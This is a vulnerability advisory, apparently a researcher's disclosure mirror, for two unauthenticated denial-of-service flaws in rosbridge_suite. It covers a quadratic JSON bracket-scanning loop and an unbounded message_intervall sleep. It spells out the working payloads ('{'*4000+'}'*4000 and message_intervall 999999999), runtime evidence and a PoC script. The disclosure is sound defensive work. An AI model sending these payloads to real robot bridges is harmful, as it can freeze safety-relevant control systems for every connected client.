# rosbridge_suite — unauthenticated O(n^2) JSON extraction CPU DoS + second unbounded-sleep sink (CAN-2026-2045608)

**MITRE CAN:** CAN-2026-2045608
**Evidence date:** 2026-12-12 (mirror)  
**Status:** CVE ID requested via MITRE CNA-LR; this page is the durable evidence mirror.  
**Contact:** waterhunter2000@gmail.com

---

## Finding writeup

```
# CAN-2026-2045608 — rosbridge Protocol.incoming O(n²) JSON 提取循环 DoS

> 目标：RobotWebTools/rosbridge_suite（全维护分支）
> 类型：CWE-400 Uncontrolled Resource Consumption（协议层 CPU DoS）
> 提交：MITRE CNA-LR **CAN-2026-2045608**（2026-11-26 提交成功，Reserved 表已消失）
> 厂商通报：bsowa123@gmail.com + security@openrobotics.org（2026-11-26，第 3 封同审计报告，Sent 核实）
> 公开证明：https://github.com/waterhunter2000-svg/vulnerability-reports/issues/17（匿名 200）

## 根因
`rosbridge_library/src/rosbridge_library/protocol.py` `Protocol.incoming()`（L165-172）：
```python
opening_brackets = [i for i, letter in enumerate(self.buffer) if letter == "{"]
closing_brackets = [i for i, letter in enumerate(self.buffer) if letter == "}"]
for start in opening_brackets:
    for end in closing_brackets:
        try:
            msg = self.deserialize(self.buffer[start : end + 1])
```
整体反序列化失败时对缓冲区做 **O(开口×闭口) 次 json.loads**；失败时缓冲区**永不清理**
（后续每条消息重复全量二次方扫描）。

## 实测
| 层级 | 结果 |
|---|---|
| 逻辑层（容器内逐字算法） | n=2000 → 7.05s；n=4000 → 28.73s（严格二次方） |
| 端到端（真实 RosbridgeProtocol） | **一条 8,000 字节 WS 消息 → 容器 CPU 101.74%，锁死 8 分钟+**（观察窗口内人工中止），期间正常消息无法处理 |

## 影响
默认无鉴权 rosbridge：单个未认证客户端一条 8KB 消息 → 桥控制面分钟级~持续不可用。
机器人桥不可用=安全相关 DoS。

## 查重
- NVD `rosbridge`：0 条；仓库 GHSA 仅 params_glob（无关）
- issues 搜索 incoming buffer/bracket/quadratic：无覆盖此循环的条目（相关 perf 修复为别处代码路径）

## 文件
| 文件 | 说明 |
|---|---|
| poc_dos_logic.py | 逻辑层量级验证脚本（可复现 7s/28.7s） |
| evidence_20261126.txt | 端到端 CPU 101.74% + 消息阻塞证据 |


## 附：第二 DoS sink（2026-11-28 夜间新增，运行时三态全过）

`protocol.py L214-215`：客户端任意消息可设 `message_intervall`（仅 is_number 校验，**无上限**）；
L287/L291：`send()` 尾部 `time.sleep(delay_between_messages)`；
`rosbridge_websocket.py L289`：SingleThreadedExecutor 单线程共享全部客户端。

| 层级 | 结果 |
|---|---|
| 基线 | 受害者 B 订阅 /chatter，4 秒收 10 条 |
| 攻击 | A 订阅同主题 + `message_intervall: 999999999` |
| 受害 | B 5 秒收 0 条 ✓；新客户端 C 5 秒收 0 条 ✓ |

运行时脚本：`poc_intervall_dos.py`（B before/after + 新客户端 C 三探针）。
厂商邮件④（11-28 Sent）+ issues/17 评论追加 + MITRE update 邮件已发。
独立 sink（发送路径 vs 解析路径，同 CWE-400 族），MITRE 可拆分或合并出号均可。
```

## Runtime PoC evidence

```
rosbridge O(n²) JSON 提取循环 DoS — 运行时证据
日期: 2026-11-26
影响版本: 全维护分支（ros2/master/humble/...）— protocol.py L165-172
根因: Protocol.incoming() 在整体反序列化失败时，对缓冲区做
  opening_brackets = [i for i,ch in enumerate(buffer) if ch=='{']
  closing_brackets = [i for i,ch in enumerate(buffer) if ch=='}']
  for start in opening_brackets: for end in closing_brackets: json.loads(buffer[start:end+1])
即 O(open×close) 次 json.loads，且失败时 buffer 永不清理（后续每条消息重复全量扫描）。

=== 逻辑层量级实测（容器内逐字算法） ===
n=2000  (400 万组合)   -> 7.05 秒
n=4000  (1600 万组合)  -> 28.73 秒   （严格二次方）

=== 端到端实测（真实 RosbridgeProtocol，rclpy 环境） ===
攻击载荷: '{'*4000 + '}'*4000 = 8,000 字节，单条 WebSocket 消息
结果: rosbridge 容器 CPU 101.74%（单核打满），持续 8 分钟+ 未完成（人工中止）
正常消息在攻击期间无法被处理（同队列阻塞）

=== 影响 ===
默认无鉴权 rosbridge：单个未认证客户端一条 8KB 消息 → 单核进程分钟级~小时级锁死，
所有已连接客户端（含正常 UI/控制会话）阻塞。机器人控制桥不可用=安全相关 DoS。
```

## Second sink evidence

```
rosbridge message_intervall DoS（发送路径阻塞共享 SingleThreadedExecutor）— 运行时证据
日期: 2026-11-28（夜间班）
环境: ROS2 Humble 容器 + rosbridge_server（默认配置，SingleThreadedExecutor）+ websocket_client

=== 根因（rosbridge_library/src/rosbridge_library/protocol.py）===
L214-215: 客户端任意消息可设置 message_intervall，仅 is_number 校验（无上限）：
    if "message_intervall" in msg and is_number(msg["message_intervall"]):
        self.delay_between_messages = msg["message_intervall"]
L287/L291: send() 尾部 time.sleep(self.delay_between_messages) — 发送路径阻塞点
执行器: rosbridge_websocket L289 SingleThreadedExecutor（默认）单线程共享，
        L292 spin_thread —— 所有客户端的订阅回调/数据发送都在这一个线程

=== 运行时三态（poc_intervall_dos.py）===
1. 基线: 持续发布 /chatter，受害者 B 订阅 4 秒收 10 条 ✓
2. 攻击: 客户端 A 订阅同主题并附 message_intervall=999999999
3. 受害: B 5 秒收 0 条（停摆）✓；新客户端 C 订阅 5 秒收 0 条 ✓
判定: DOS-CONFIRMED — 一个未认证连接（8KB 级订阅消息）永久阻塞共享执行器，
      所有已连接客户端的数据推送停摆，新客户端无法获得任何主题数据

=== 与 CAN-2026-2045608 的关系 ===
CAN-2026-2045608 = 解析路径 DoS（protocol.py incoming() O(n²) 括号扫描）
本条 = 发送路径 DoS（send() 无界 sleep 阻塞共享执行器）—— 不同 sink、不同代码路径、不同 CWE 触发面
（CWE-400 同族但独立函数），构成 rosbridge DoS 家族的两个独立入口
```

## PoC script

```python
#!/usr/bin/env python3
"""rosbridge O(n²) JSON 提取循环 DoS —— 逻辑层量级验证（逐字对应 protocol.py L165-172 算法）"""
import json, time, sys

def vuln_logic(buffer):
    msg = None
    opening = [i for i, ch in enumerate(buffer) if ch == "{"]
    closing = [i for i, ch in enumerate(buffer) if ch == "}"]
    for start in opening:
        for end in closing:
            try:
                msg = json.loads(buffer[start:end+1])
                if msg.get("op") is not None:
                    return "parsed"
            except Exception:
                pass
    return "failed"

for n in [int(x) for x in (sys.argv[1:] or [2000, 4000])]:
    buf = ("{" * n) + ("}" * n)
    t0 = time.time()
    r = vuln_logic(buf)
    print(f"n={n} combos={n*n} elapsed={time.time()-t0:.2f}s result={r}")
```
